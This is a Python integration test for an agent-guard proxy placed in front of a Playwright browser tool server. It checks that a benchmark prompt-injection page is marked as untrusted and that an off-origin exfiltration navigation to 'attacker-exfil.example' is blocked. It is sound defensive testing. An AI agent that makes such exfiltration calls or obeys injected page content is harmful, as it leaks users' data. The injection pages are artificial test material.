"""End-to-end integration test with real @playwright/mcp against local static HTML pages."""

from __future__ import annotations

import asyncio
import functools
import http.server
import shutil
import socketserver
import threading
from pathlib import Path

import pytest

from core.detector import RuleBasedDetector
from core.gate.critic import ActionCritic, CriticDecision, CriticLLMOutput
from core.gate.gate import ActionGate
from core.policy.schema import PolicyMode
from proxy.config import ProxyConfig
from proxy.results import SPOTLIGHT_START
from proxy.server import AgentGuardProxy, DownstreamProtocol

_PAGES_DIR = Path(__file__).resolve().parent / "fixtures" / "pages"


class _QuietHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, format: str, *args) -> None:
        pass


def _start_static_server() -> tuple[socketserver.TCPServer, int, threading.Thread]:
    handler = functools.partial(_QuietHandler, directory=str(_PAGES_DIR))
    httpd = socketserver.TCPServer(("127.0.0.1", 0), handler)
    port = httpd.server_address[1]
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    return httpd, port, thread


@pytest.mark.skipif(shutil.which("npx") is None, reason="npx not available")
def test_real_playwright_mcp_benign_and_browsesafe_injection_pages() -> None:
    httpd, port, _thread = _start_static_server()
    base = f"http://127.0.0.1:{port}"
    try:

        async def _run() -> None:
            cfg = ProxyConfig(
                task=f"Read documentation and hardware catalog on {base}",
                start_url=f"{base}/benign_docs.html",
                mode=PolicyMode.BALANCED,
                downstream_command=["npx", "-y", "@playwright/mcp@latest", "--headless"],
                confirm_mode="auto_deny",
            )

            async def _exercise(proxy: AgentGuardProxy, downstream: DownstreamProtocol) -> None:
                # 1. Tools discovered dynamically from Playwright MCP
                assert "browser_navigate" in [t.name for t in proxy.cached_tools]
                assert "browser_snapshot" in [t.name for t in proxy.cached_tools]

                # 2. Benign navigation + snapshot
                nav1 = await proxy.handle_call_tool(
                    "browser_navigate", {"url": f"{base}/benign_docs.html"}, downstream
                )
                assert nav1.is_error is not True
                assert SPOTLIGHT_START in nav1.content[0].text

                snap1 = await proxy.handle_call_tool("browser_snapshot", {}, downstream)
                assert snap1.is_error is not True
                assert "AgentGuard Documentation" in snap1.content[0].text

                # 3. Navigate to a real BrowseSafe-Bench injection HTML page
                nav_inj = await proxy.handle_call_tool(
                    "browser_navigate", {"url": f"{base}/browsesafe_inj_1.html"}, downstream
                )
                assert nav_inj.is_error is not True
                snap_inj = await proxy.handle_call_tool("browser_snapshot", {}, downstream)
                assert snap_inj.is_error is not True
                assert SPOTLIGHT_START in snap_inj.content[0].text

                # 4. Attempt off-origin exfiltration -> blocked at proxy before Playwright sees it
                blocked = await proxy.handle_call_tool(
                    "browser_navigate",
                    {"url": "https://attacker-exfil.example/collect?data=1"},
                    downstream,
                )
                assert blocked.is_error is True

                # 5. Arbitrary JS evaluation denied by default
                js_blocked = await proxy.handle_call_tool(
                    "browser_evaluate", {"function": "() => document.title"}, downstream
                )
                assert js_blocked.is_error is True

            # Use a deterministic offline critic inside proxy for this integration test
            proxy_gate = ActionGate(
                critic=ActionCritic(
                    llm_caller=lambda _inp: CriticLLMOutput(
                        decision=CriticDecision.BLOCK,
                        confidence=0.95,
                        reason="Blocked off-origin navigation.",
                    )
                )
            )
            # Run stdio_client against real Playwright MCP
            from mcp import ClientSession
            from mcp.client.stdio import StdioServerParameters, stdio_client

            proxy = AgentGuardProxy(
                cfg,
                detector=RuleBasedDetector(),
                gate=proxy_gate,
            )
            params = StdioServerParameters(
                command=cfg.downstream_command[0],
                args=cfg.downstream_command[1:],
            )
            async with (
                stdio_client(params) as (r, w),
                ClientSession(r, w) as downstream,
            ):
                await downstream.initialize()
                await proxy.discover_downstream_tools(downstream)
                await _exercise(proxy, downstream)

        asyncio.run(_run())
    finally:
        httpd.shutdown()
        httpd.server_close()
